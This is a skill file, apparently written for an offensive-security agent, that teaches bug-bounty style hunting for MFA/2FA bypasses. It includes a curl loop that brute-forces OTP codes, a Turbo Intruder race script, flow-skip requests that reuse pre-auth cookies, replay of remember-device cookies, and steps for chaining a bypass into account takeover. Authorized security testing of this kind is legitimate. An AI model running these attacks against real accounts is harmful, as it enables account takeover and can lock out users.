---
name: hunt-mfa-bypass
description: 'Hunts multi-factor / two-factor authentication (MFA/2FA) bypass on web and mobile
  auth flows — any second-factor step between password and the authenticated session: OTP/TOTP,
  SMS/email codes, push approval, backup/recovery codes, and remember-this-device. Covers OTP
  brute force when the verify endpoint has no rate limit (1M six-digit space), OTP reuse / no
  invalidation after first use, response and status-code manipulation (change false→true, 4xx→200),
  flow-skip by requesting the post-MFA endpoint directly with a pre-auth cookie, OTP submission
  race (concurrent codes before consumption), low-entropy backup-code brute, remember-device
  cookie forgery / cross-IP reuse without binding, OAuth device-code and SSO flows that omit the
  MFA claim, password-reset or email-change paths that skip MFA, and JWT/amr/acr/auth_time
  inspection for step-up. Use when testing an OTP/2FA/MFA verify step, a remember-device cookie,
  a backup-code field, or whether a sensitive endpoint enforces step-up auth. Activates for OTP,
  TOTP, 2FA, MFA, verify-code, backup codes, remember-device, amr/acr claims, and Turbo Intruder.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- MFA-bypass
- 2FA
- OTP
- authentication
- rate-limiting
- backup-codes
- remember-device
- account-takeover
- bug-bounty
- ATT&CK-T1111
- ATT&CK-T1621
- OWASP-A07
- CWE-287
- CWE-307
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1111
- T1621
- T1556
owasp:
- A07:2021-Identification-and-Authentication-Failures
related_skills:
- hunt-auth-bypass
- hunt-session
- hunt-oauth
---
# Hunt: MFA / 2FA Bypass

## When to Use

Use this skill when the target enforces a second authentication factor — OTP/TOTP, SMS/email
codes, push approval, backup/recovery codes, or remember-this-device — and you want to reach the
authenticated state without satisfying it legitimately. **MFA bypass is a primitive; account
takeover (ATO) is the destination** — a bypass matters because it collapses the last barrier
after a password (or a password-reset) into the full session.

Every verify-code endpoint, backup-code field, remember-device cookie, OAuth device-code flow,
and SSO assertion is a candidate. Priority work:

- **OTP brute / reuse** — no rate limit on the verify endpoint, or a code valid after first use.
- **Flow-skip** — hitting the post-MFA endpoint directly with the pre-2FA cookie.
- **Response/status manipulation** — flipping a client-trusted `verified:false` or a 4xx→200.
- **Backup-code brute** — 6–8 digit recovery codes with feasible entropy.
- **Remember-device forgery** — a trust cookie reusable across IPs/browsers with no binding.
- **MFA-skipping side paths** — password reset, email change, or SSO that never re-challenges.

**Authorization:** only test accounts and tenants covered by an explicit, written engagement
scope. Use **your own** test accounts for brute/race/skip tests — never brute a real user's OTP
or target a victim's recovery codes. Rate-limit testing can lock accounts; coordinate with the
client before high-volume runs.

## Prerequisites

- Burp Suite (Proxy + Turbo Intruder for brute and OTP-race) or an equivalent intercepting proxy.
- Two test accounts you control, both MFA-enabled, plus a clean browser profile for cookie tests.
- A JWT decoder (`jwt.io` offline or `base64 -d` the middle segment) to inspect `amr`/`acr`/
  `auth_time` claims.
- The full captured login→2FA→session request chain to map every state transition.

## The Proof Gate (read first — non-negotiable)

The finding is **reaching the authenticated state (or a step-up-protected action) without the
second factor** — proven by an authenticated response, not by a suggestive error.

**NOT confirmation:**
- A `200` on the verify endpoint with the **wrong** code but no session cookie issued — the
  request was accepted, not the auth.
- A different error message for a valid vs invalid OTP — an oracle, not a bypass.
- Reaching a page that merely *renders* but returns 401/redirects on its data calls.

**IS confirmation:**
- A valid **session cookie / bearer token** issued (or the post-login redirect with an
  authenticated body) without supplying the real second factor.
- A step-up-protected action (change email, view secrets, transfer) succeeding with a session
  that never passed MFA — confirm the side effect, not just the page.
- A JWT whose `amr`/`acr` shows no MFA yet is accepted at a sensitive endpoint.

**Workflow:** capture the legitimate post-MFA session as a baseline → attempt each bypass →
claim success only when an equivalent authenticated session or side effect is obtained without
the factor. An accepted request with no session is retracted.

## Workflow

### Step 1 — Map the auth state machine
Trace every transition in Burp: `POST /login` (password) → `POST /2fa/verify` (factor) →
session issuance. Note the cookie set after password but before 2FA (the pre-auth cookie), and
which endpoints each cookie unlocks.

### Step 2 — OTP brute force (no rate limit)
```bash
# Test whether the verify endpoint rate-limits at all (use YOUR account)
for c in $(seq -w 0 999999); do
  code=$(curl -s -o /dev/null -w "%{http_code}" -X POST "https://$TARGET/2fa/verify" \
    -H "Cookie: $PREAUTH" -H "Content-Type: application/json" -d "{\"otp\":\"$c\"}")
  [ "$code" = "200" ] && { echo "HIT: $c"; break; }
done
```
In Burp, use Turbo Intruder for speed; a 1M six-digit space is feasible only with no/weak limit.
Also test OTP **reuse**: submit a known-good code twice — acceptance the second time = no
invalidation.

### Step 3 — OTP submission race
If a per-code "already used" check and the consume are separate, concurrent submits of one code
can both pass:
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=1,
                           requestsPerConnection=30, engine=Engine.BURP2)
    for i in range(30):
        engine.queue(target.req, gate='otp')   # same valid code in each
    engine.openGate('otp')
def handleResponse(req, interesting):
    if req.status in ('200','302'): table.add(req)
```

### Step 4 — Flow-skip (request the post-MFA endpoint directly)
```bash
# After password only (pre-auth cookie), call the endpoint that should require 2FA
curl -sk "https://$TARGET/dashboard" -H "Cookie: $PREAUTH" -i | head -20
curl -sk -X POST "https://$TARGET/api/account/settings" -H "Cookie: $PREAUTH" -d '{}'
# Authenticated data returned with only the pre-2FA cookie = flow-skip bypass
```

### Step 5 — Response / status manipulation
Intercept the verify response; if the client trusts a body field or status, flip it:
```
# 2FA response:  {"verified": false, "status": "MFA_REQUIRED"}
# Tamper to:     {"verified": true,  "status": "OK"}            (HTTP 403 -> 200)
```
Only a real bug if the *server* then issues a session — re-test the next request for auth.

### Step 6 — Backup / recovery codes
Brute low-entropy recovery codes the same way as OTP (your account); check format (6–8 digits =
feasible). Test whether used backup codes are invalidated.

### Step 7 — Remember-device forgery
```bash
# Capture the trust cookie, then replay from a different IP/browser/account
curl -sk "https://$TARGET/login" -H "Cookie: remember_device=$TRUST" -i
# Inspect the cookie: is it a random server token (bound) or a guessable/forgeable value
# (e.g. base64 user id, HMAC with a leaked/empty key)? Reuse across IPs without re-challenge = bug.
```

### Step 8 — MFA-skipping side paths and token claims
```bash
# Password reset / email change that returns a full session without re-challenging MFA
# SSO/OAuth: decode the issued JWT and check the factor claims
echo "$JWT" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | python3 -m json.tool
# amr should list a second factor (e.g. ["pwd","otp","mfa"]); acr a step-up level; auth_time fresh.
# Missing amr/low acr accepted at a sensitive endpoint = the factor was never enforced.
```

### Step 9 — Chain to ATO
Combine a bypass with a known/leaked password, a session-fixation or cookie-theft primitive, or
an IDOR that discloses backup codes. Document the end-to-end takeover with evidence.

## Payload / Technique Reference

| Pattern | Test | Bypass signal |
|---------|------|---------------|
| OTP brute | high-volume verify on your account | a code succeeds → no rate limit (CWE-307) |
| OTP reuse | submit a valid code twice | second acceptance → no invalidation |
| OTP race | concurrent submits of one code | multiple 200/302 → TOCTOU consume |
| Flow-skip | post-MFA endpoint with pre-auth cookie | authenticated data returned |
| Response tamper | flip `verified`/status in the 2FA response | server then issues a session |
| Backup-code brute | enumerate 6–8 digit recovery codes | a code authenticates |
| Remember-device | replay trust cookie cross-IP/browser | accepted with no re-challenge |
| SSO/device-code | inspect `amr`/`acr`/`auth_time` | MFA claim absent yet accepted |
| Side-path skip | reset/email-change/SSO returns session | no MFA re-challenge on sensitive flow |

## Validation Gate (before reporting)

Confirm all three — the grounding gate that separates a bypass from an accepted request:

1. **What can the attacker do now?** Show a valid authenticated session (cookie/token) or a
   completed step-up action obtained **without** the second factor — not a 200 on a wrong code,
   not an error-message oracle, not a page that 401s on its data.
2. **What does the victim lose?** Full ATO, access to a step-up-protected action, or the ability
   to enroll/replace the victim's factor. A bypass that only reaches non-sensitive content is
   lower severity — name the protected asset reached.
3. **Reproducible in 10 minutes from scratch?** A fresh login on your test account reproduces the
   bypass reliably (for races/brute, ≥3/5 runs), and a second person follows the captured request
   chain to the same authenticated state.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Pre-auth cookie** | Session set after password but before 2FA — flow-skip abuses it to reach post-MFA endpoints |
| **OTP race (TOCTOU)** | "Already used" check and code-consume are separate → concurrent submits both pass |
| **Remember-device binding** | A trust cookie must be bound to device/IP; unbound/forgeable = reusable bypass |
| **amr / acr / auth_time** | JWT/OIDC claims recording which factors ran, the step-up level, and freshness |
| **Step-up auth** | Re-challenging MFA for sensitive actions; its absence is a bypass class |

## Tools & Systems

- **Burp Suite + Turbo Intruder** — OTP/backup-code brute and the OTP submission race
- **Intercepting proxy** — capture the auth state machine and tamper with verify responses
- **JWT decoder** — inspect `amr`/`acr`/`auth_time` for missing-factor acceptance
- **Two test accounts** — safe brute/race/skip targets and cross-account cookie reuse

## Common Pitfalls

- **Calling an accepted request a bypass.** A 200 on the verify endpoint with no session issued
  proves nothing — require an authenticated session or side effect.
- **Bruteing a real user's OTP.** Always use your own accounts; bruteing a victim is out of scope
  and can lock them out.
- **Trusting client-side `verified` flips.** Only a bug if the *server* then authenticates the
  next request — re-test it.
- **Ignoring the side paths.** The strongest 2FA is moot if password-reset or SSO returns a
  session without re-challenging — test those flows explicitly.
- **Stopping at "MFA bypassed."** Tie it to the protected asset (ATO, step-up action) — that is
  the severity, not the bypass alone.

## Related Skills & Chains

- **hunt-auth-bypass** — MFA bypass is the second-factor case of broken authentication; password
  and primary-auth flaws compose directly with it into ATO.
- **hunt-session** — remember-device and pre-auth cookies are session artifacts; weak session
  binding/fixation turns a partial bypass into a full takeover.
- **hunt-oauth** — OAuth device-code and SSO flows that drop the MFA claim (`amr`/`acr`) are a
  primary MFA-skip path.
- Chains with race-condition technique for the OTP submission race (single-packet concurrent
  codes) and with IDOR when backup codes are disclosed cross-account.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. The source endpoint returned only a summary, so this
skill was authored from established, accurate MFA-bypass methodology (the 11 documented patterns);
see the source repo for the original report citations.*
